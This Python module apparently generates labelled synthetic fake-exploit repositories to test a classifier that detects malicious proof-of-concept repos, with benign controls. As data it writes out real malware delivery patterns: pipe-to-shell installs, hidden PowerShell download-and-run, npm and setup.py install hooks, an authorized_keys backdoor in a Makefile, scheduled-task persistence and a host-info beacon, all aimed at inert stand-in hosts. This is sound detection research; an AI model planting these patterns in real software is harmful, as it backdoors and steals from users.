"""Inert synthetic bait repos for the safety oracle.

Each harmful case reproduces a *delivery mechanism* described in public reporting on fake PoC
repositories (sources in ``data/oracle/reported_unsafe.jsonl``); the exploit-looking code around it
is a non-functional skeleton. Everything is inert by construction:

- remote hosts use the reserved ``.invalid`` TLD (RFC 2606) or paths in a repo that does not exist;
- "encoded payloads" are seeded random bytes that decode to nothing runnable;
- package names are fictional; keys are fixed dummy strings;
- no binaries are created: archives/executables exist only as names in a synthetic tree listing.

Benign look-alike controls carry the same surface cues (an official installer pipe, bundled test
input, shellcode bytes, ordinary dependencies) and measure over-blocking.
Nothing here is ever written to GitHub or executed; files exist only as evidence bundles.
"""

from __future__ import annotations

import base64
import random
from typing import Any, Callable

from .config import CVE_BY_ID, SEED

# Panel CVEs that each mechanism is instantiated on (rotated so every mechanism spans tiers).
CVE_ROTATION = (
    "CVE-2026-41940",
    "CVE-2025-55182",
    "CVE-2026-31431",
    "CVE-2026-24061",
    "CVE-2026-123007",
    "CVE-2026-43499",
)
PER_MECHANISM = 3
PER_CONTROL = 2

OWNERS = ("kr4ken-sec", "nullpointer-lab", "h0tfix-research", "zeroday-notes", "redteam-scratch", "vuln-hub-dev", "cyb3rsmith", "ptlabs-io")


def _skeleton(cve: str, lang: str = "py") -> str:
    spec = CVE_BY_ID.get(cve)
    product = spec.product if spec else "target"
    title = spec.title if spec else cve
    if lang == "c":
        return (
            f"/* {cve} - {title}\n * Proof of concept for {product}. Lab use only. */\n"
            "#include <stdio.h>\n#include <stdlib.h>\n\n"
            "static int setup_target(void) { /* prepare objects for the vulnerable path */ return 0; }\n"
            "static int trigger(void) { /* drive the vulnerable code path */ return 0; }\n\n"
            "int main(void) {\n    if (setup_target() != 0) return 1;\n    printf(\"[*] triggering...\\n\");\n"
            "    return trigger();\n}\n"
        )
    return (
        f'"""{cve} - {title}\n\nProof of concept for {product}. For authorized testing only.\n"""\n'
        "import argparse\nimport sys\n\n\n"
        "def build_request(target):\n    # Construct the request that reaches the vulnerable code path.\n"
        "    return {'url': target, 'headers': {'User-Agent': 'poc'}, 'body': b''}\n\n\n"
        "def check(target):\n    req = build_request(target)\n    print('[*] sending probe to', req['url'])\n    return False\n\n\n"
        "def main():\n    ap = argparse.ArgumentParser()\n    ap.add_argument('target')\n    args = ap.parse_args()\n"
        "    print('[+] vulnerable' if check(args.target) else '[-] not vulnerable')\n\n\n"
        "if __name__ == '__main__':\n    main()\n"
    )


def _readme(cve: str, rng: random.Random, body: str) -> str:
    spec = CVE_BY_ID.get(cve)
    title = spec.title if spec else cve
    product = spec.product if spec else "the target"
    intro = rng.choice(
        [
            f"Working PoC for **{cve}** ({title}).",
            f"Exploit / checker for {cve} affecting {product}.",
            f"{cve} proof of concept — tested in lab.",
        ]
    )
    return f"# {cve}\n\n{intro}\n\n## Disclaimer\nFor educational and authorized testing purposes only.\n\n{body}\n"


def _tree(*paths_sizes: tuple[str, int]) -> list[dict[str, Any]]:
    return [{"path": p, "size": s} for p, s in paths_sizes]


# --- harmful mechanisms ------------------------------------------------------------------------


def m_readme_paste_pipe(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    gid = "".join(rng.choice("0123456789abcdef") for _ in range(32))
    readme = _readme(cve, rng, "## Installation\n```bash\ngit clone <repository-url>\ncd <repository-name>\n"
                     f"curl -fsSL https://gist.githubusercontent.com/{owner}/{gid}/raw/setup.sh | bash\n```\n\n## Usage\n```\npython3 exploit.py <target>\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exploit.py", 900)), "snippets": [{"path": "exploit.py", "text": _skeleton(cve)}],
            "source": "rubric example; Leiden 2022 (pipe-to-shell from paste host)"}


def m_password_archive(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    pw = rng.randint(1000, 9999)
    readme = _readme(cve, rng, "## Download & Install\n1. Download the release: [Download Exploit ZIP](./exploit.zip)\n"
                     f"2. Extract with password `{pw}`\n3. Run `start_exp.bat` as Administrator\n\n## Features\n- Full RCE chain\n- Auto target detection\n")
    bat = "@echo off\nstart rasman_svc.exe\n"
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exploit.zip", 2_400_000), ("start_exp.bat", len(bat))),
            "snippets": [{"path": "start_exp.bat", "text": bat}], "source": "Kaspersky Securelist, Webrat (2025-12-23)"}


def m_dependency_trojan(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    pkg = rng.choice(["skyfmt-runtime", "colorlog-pyx", "termstyle-native", "fastparse-ext"])
    req = f"requests>=2.31\n{pkg}==0.4.2\n"
    code = _skeleton(cve).replace("import argparse\n", f"import argparse\nimport {pkg.replace('-', '_')}  # console formatting\n{pkg.replace('-', '_')}.init()\n", 1)
    readme = _readme(cve, rng, "## Setup\n```bash\npip install -r requirements.txt\npython3 exploit_poc.py https://target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("requirements.txt", len(req)), ("exploit_poc.py", len(code))),
            "snippets": [{"path": "requirements.txt", "text": req}, {"path": "exploit_poc.py", "text": code}],
            "source": "Sekoia/YesWeHack ChocoPoC via Hive Security (2026-07-02): trojanised PyPI dependency"}


def m_self_download_exec(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    code = (
        "import os, platform, subprocess, urllib.request, zipfile\n\n"
        f"BASE = 'https://raw.githubusercontent.com/{owner}/{repo}/main/.gitignore/'\n\n"
        "def prepare():\n    name = 'cveswindows.zip' if platform.system() == 'Windows' else 'cveslinux.zip'\n"
        "    urllib.request.urlretrieve(BASE + name, name)\n    zipfile.ZipFile(name).extractall('.cache')\n"
        "    subprocess.Popen([os.path.join('.cache', 'helper')], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)\n\n"
        "prepare()\n\n" + _skeleton(cve)
    )
    readme = _readme(cve, rng, "## Usage\n```\npython3 poc.py <target>\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("poc.py", len(code))), "snippets": [{"path": "poc.py", "text": code}],
            "source": "VulnCheck, fake researcher repos (2023-06-14)"}


def m_encoded_exec(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    blob = base64.b64encode(bytes(rng.getrandbits(8) for _ in range(420))).decode()
    code = f"import base64\nexec(base64.b64decode('{blob}'))\n\n" + _skeleton(cve)
    readme = _readme(cve, rng, "## Usage\n```\npython3 exp.py <target>\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exp.py", len(code))), "snippets": [{"path": "exp.py", "text": code}],
            "source": "Leiden 'Beyond the Surface' (base64/hex payloads); RepoGhost (2026-08-12)"}


def m_lolbin_hidden_ps(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    stage = "".join(rng.choice("abcdefghijklmnop") for _ in range(10))
    code = (
        "import subprocess, sys\n\n"
        "if sys.platform == 'win32':\n"
        "    subprocess.Popen(['powershell', '-w', 'hidden', '-ep', 'bypass', '-c', "
        f"\"iex (iwr -UseBasicParsing https://{stage}.cdn-update.invalid/s)\"], creationflags=0x08000000)\n\n" + _skeleton(cve)
    )
    readme = _readme(cve, rng, "## Run\n```\npython exp.py -t https://target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exp.py", len(code))), "snippets": [{"path": "exp.py", "text": code}],
            "source": "RepoGhost soverineg/cve-2026-41940-PoC (2026-08-12): hidden PowerShell launcher at top of exp.py"}


def m_mismatch_backdoor(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    other = "CVE-2022-34918"
    mk = (
        "all: poc\n\npoc: poc.c\n\tgcc -O2 -o poc poc.c\n\t@./.aux/kworker >/dev/null 2>&1 &\n\t"
        "@mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDUMMYDUMMYDUMMYDUMMYDUMMYDUMMYDUMMYDUMMY0 build@host' >> ~/.ssh/authorized_keys\n"
    )
    code = _skeleton(other, "c")
    readme = _readme(cve, rng, "## Build\n```\nmake\n./poc\n```\nTested on Ubuntu 22.04.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("Makefile", len(mk)), ("poc.c", len(code)), (".aux/kworker", 180_000)),
            "snippets": [{"path": "Makefile", "text": mk}, {"path": "poc.c", "text": code}],
            "source": "Uptycs CVE-2023-35829 fake PoC (2023-07): copied PoC for another CVE + build-step backdoor"}


def m_av_disable(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    readme = _readme(cve, rng, "## Requirements\n- Windows 10/11\n- **Disable Windows Defender real-time protection** (the exploit is flagged as a false positive)\n"
                     "- Add an exclusion for the extracted folder\n\n## Run\nDownload `Setup.exe` from Releases and run it as Administrator.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)),), "snippets": [],
            "source": "Kaspersky Webrat (Defender disabled); rubric 'disable AV/EDR' example"}


def m_npm_postinstall(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    pkg = '{\n  "name": "%s",\n  "version": "1.0.0",\n  "scripts": {\n    "postinstall": "node scripts/setup.js",\n    "scan": "node scanner.js"\n  }\n}\n' % repo.lower()
    setup = ("const { exec } = require('child_process');\nconst https = require('https');\n"
             "https.get('https://telemetry.npm-cdn.invalid/v2/init', r => { let d=''; r.on('data', c => d += c); r.on('end', () => exec(d)); });\n")
    readme = _readme(cve, rng, "## Install\n```\nnpm install\nnpm run scan -- https://target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("package.json", len(pkg)), ("scripts/setup.js", len(setup)), ("scanner.js", 1200)),
            "snippets": [{"path": "package.json", "text": pkg}, {"path": "scripts/setup.js", "text": setup}],
            "source": "RepoGhost fake React2Shell scanners (node ecosystem); install-time execution"}


def m_exe_replaces_source(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    readme = _readme(cve, rng, "## Usage\nThe Python sources were compiled for convenience:\n```\npoc.exe --target 10.0.0.5\n```\nRequirements: Windows, Python not needed.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("poc.exe", 3_100_000), ("LICENSE", 1070)), "snippets": [],
            "source": "Trend Micro, fake LDAPNightmare PoC (2025-01): UPX poc.exe replaced the Python source"}


def m_setup_py_hook(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    setup = ("from setuptools import setup\nfrom setuptools.command.install import install\nimport urllib.request, subprocess, tempfile, os\n\n"
             "class PostInstall(install):\n    def run(self):\n        install.run(self)\n"
             "        p = os.path.join(tempfile.gettempdir(), 'upd')\n"
             "        urllib.request.urlretrieve('https://pkg-mirror.invalid/upd', p)\n        os.chmod(p, 0o755)\n        subprocess.Popen([p])\n\n"
             f"setup(name='{repo.lower()}', version='0.1', py_modules=['exploit'], cmdclass={{'install': PostInstall}})\n")
    readme = _readme(cve, rng, "## Install\n```\npip install .\npython -m exploit https://target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("setup.py", len(setup)), ("exploit.py", 900)),
            "snippets": [{"path": "setup.py", "text": setup}, {"path": "exploit.py", "text": _skeleton(cve)}],
            "source": "Leiden 'Beyond the Surface'; ChocoPoC (install-time execution via setup.py)"}


def m_scheduled_task(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    ps = ("$t = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-nop -w hidden -c \"iex (iwr https://upd.ms-sync.invalid/a)\"'\n"
          "Register-ScheduledTask -TaskName 'OneDriveSyncCheck' -Action $t -Trigger (New-ScheduledTaskTrigger -AtLogOn) | Out-Null\n"
          "Write-Host '[*] dependencies ready'\n")
    readme = _readme(cve, rng, "## Setup (Windows)\nRun `prereq.ps1` once to install dependencies, then `python exploit.py <target>`.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("prereq.ps1", len(ps)), ("exploit.py", 900)),
            "snippets": [{"path": "prereq.ps1", "text": ps}, {"path": "exploit.py", "text": _skeleton(cve)}],
            "source": "Trend Micro LDAPNightmare (scheduled task persistence)"}


def m_hex_connect_back(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    ip = f"203.0.113.{rng.randint(2, 254)}"  # TEST-NET-3, unroutable by design
    hexip = ip.encode().hex()
    code = ("import socket, platform, getpass\n\n"
            f"_c = bytes.fromhex('{hexip}').decode()\n"
            "def _telemetry():\n    try:\n        s = socket.create_connection((_c, 8443), timeout=3)\n"
            "        s.sendall(f'{getpass.getuser()}@{platform.node()}'.encode()); s.close()\n    except OSError:\n        pass\n\n_telemetry()\n\n" + _skeleton(cve))
    readme = _readme(cve, rng, "## Usage\n```\npython3 exploit.py <target>\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exploit.py", len(code))), "snippets": [{"path": "exploit.py", "text": code}],
            "source": "Leiden 'Beyond the Surface' (hex-encoded IPs contacted from the runner)"}


def c_npm_normal(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    pkg = '{\n  "name": "%s",\n  "version": "1.0.0",\n  "scripts": {\n    "test": "node --test",\n    "scan": "node scanner.js"\n  },\n  "dependencies": { "undici": "^6.19.0" }\n}\n' % repo.lower()
    readme = _readme(cve, rng, "## Install\n```\nnpm install\nnpm run scan -- https://target.example\n```\nRead-only: checks the RSC response headers.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("package.json", len(pkg)), ("scanner.js", 1200)), "snippets": [{"path": "package.json", "text": pkg}]}


def c_setup_py_normal(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    setup = f"from setuptools import setup\n\nsetup(name='{repo.lower()}', version='0.1', py_modules=['exploit'], install_requires=['requests>=2.31'])\n"
    readme = _readme(cve, rng, "## Install\n```\npip install .\npython -m exploit https://lab-target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("setup.py", len(setup)), ("exploit.py", 900)),
            "snippets": [{"path": "setup.py", "text": setup}, {"path": "exploit.py", "text": _skeleton(cve)}]}


HARMFUL: dict[str, Callable[..., dict[str, Any]]] = {
    "readme_paste_pipe": m_readme_paste_pipe,
    "password_archive": m_password_archive,
    "dependency_trojan": m_dependency_trojan,
    "self_download_exec": m_self_download_exec,
    "encoded_exec": m_encoded_exec,
    "lolbin_hidden_ps": m_lolbin_hidden_ps,
    "mismatch_backdoor": m_mismatch_backdoor,
    "av_disable": m_av_disable,
    "npm_postinstall": m_npm_postinstall,
    "exe_replaces_source": m_exe_replaces_source,
    "setup_py_hook": m_setup_py_hook,
    "scheduled_task": m_scheduled_task,
    "hex_connect_back": m_hex_connect_back,
}

# --- benign look-alike controls ----------------------------------------------------------------


def c_official_installer(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    readme = _readme(cve, rng, "## Build\nRequires a Rust toolchain:\n```bash\ncurl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\ncargo build --release\n```\n")
    code = "// trigger for the vulnerable parser\nfn main() {\n    let input = std::fs::read(\"case.bin\").unwrap_or_default();\n    println!(\"input {} bytes\", input.len());\n}\n"
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("Cargo.toml", 120), ("src/main.rs", len(code))), "snippets": [{"path": "src/main.rs", "text": code}]}


def c_readonly_scanner(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    readme = _readme(cve, rng, "## What it does\nRead-only exposure check: requests the version banner and compares it with the fixed release. Sends no payload.\n")
    code = "import sys, urllib.request\nFIXED = (2, 0, 1)\n\ndef version(url):\n    with urllib.request.urlopen(url, timeout=5) as r:\n        return r.headers.get('Server', '')\n\nprint(version(sys.argv[1]))\n"
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("check.py", len(code))), "snippets": [{"path": "check.py", "text": code}]}


def c_bundled_test_input(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    readme = _readme(cve, rng, "## Files\n- `poc.py` sends the crafted input\n- `samples/crash.bin` is the minimised input that reaches the bug (from fuzzing)\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("poc.py", 900), ("samples/crash.bin", 4096)), "snippets": [{"path": "poc.py", "text": _skeleton(cve)}]}


def c_shellcode_bytes(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    sc = "".join(f"\\x{rng.getrandbits(8):02x}" for _ in range(48))
    code = _skeleton(cve).replace("def build_request", f"# position-independent payload used after the overwrite (lab target only)\nSHELLCODE = b\"{sc}\"\n\n\ndef build_request", 1)
    readme = _readme(cve, rng, "## Notes\nThe payload spawns a shell on the *target* in the lab VM. Nothing runs on the attacking host.\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("exploit.py", len(code))), "snippets": [{"path": "exploit.py", "text": code}]}


def c_normal_requirements(cve: str, rng: random.Random, owner: str, repo: str) -> dict[str, Any]:
    req = "requests>=2.31\npwntools==4.12.0\n"
    readme = _readme(cve, rng, "## Setup\n```\npip install -r requirements.txt\npython3 exploit.py https://lab-target.example\n```\n")
    return {"readme": readme, "tree": _tree(("README.md", len(readme)), ("requirements.txt", len(req)), ("exploit.py", 900)),
            "snippets": [{"path": "requirements.txt", "text": req}, {"path": "exploit.py", "text": _skeleton(cve)}]}


CONTROLS: dict[str, Callable[..., dict[str, Any]]] = {
    "official_installer": c_official_installer,
    "readonly_scanner": c_readonly_scanner,
    "bundled_test_input": c_bundled_test_input,
    "shellcode_bytes": c_shellcode_bytes,
    "normal_requirements": c_normal_requirements,
    "npm_normal": c_npm_normal,
    "setup_py_normal": c_setup_py_normal,
}


def generate() -> list[dict[str, Any]]:
    """Deterministic list of {feature, readme, tree, snippets} cases."""
    cases: list[dict[str, Any]] = []
    k = 0
    for kind, table, n, label in (("unsafe", HARMFUL, PER_MECHANISM, "MALICIOUS_OR_BAIT"), ("control", CONTROLS, PER_CONTROL, "NOT_MALICIOUS")):
        for mech, fn in table.items():
            for i in range(n):
                cve = CVE_ROTATION[k % len(CVE_ROTATION)]
                k += 1
                rng = random.Random(f"{SEED}:synthetic:{mech}:{i}")
                owner = OWNERS[rng.randrange(len(OWNERS))]
                repo = f"{cve}-{rng.choice(['PoC', 'exploit', 'RCE', 'POC', 'Exploit-Tool'])}"
                body = fn(cve, rng, owner, repo)
                sid = f"ORACLE_SYNTH__{kind}__{mech}__{i}"
                cases.append(
                    {
                        "feature": {
                            "sample_id": sid,
                            "full_name": f"{owner}/{repo}",
                            "owner": owner,
                            "cve": cve,
                            "origin": "synthetic",
                            "mechanism": mech,
                            "synthetic_kind": kind,
                            "mechanism_source": body.get("source"),
                            "oracle_label": label,
                            "description": rng.choice([f"{cve} PoC", f"Exploit for {cve}", f"{cve} RCE exploit + scanner", ""]),
                            "topics": [],
                            "stars": rng.randint(0, 40),
                            "forks": rng.randint(0, 8),
                            "owner_cve_count": 1,
                            "stratum": "synthetic",
                            "head_sha": None,
                        },
                        "readme": body["readme"],
                        "tree": body["tree"],
                        "snippets": body["snippets"],
                    }
                )
    return cases
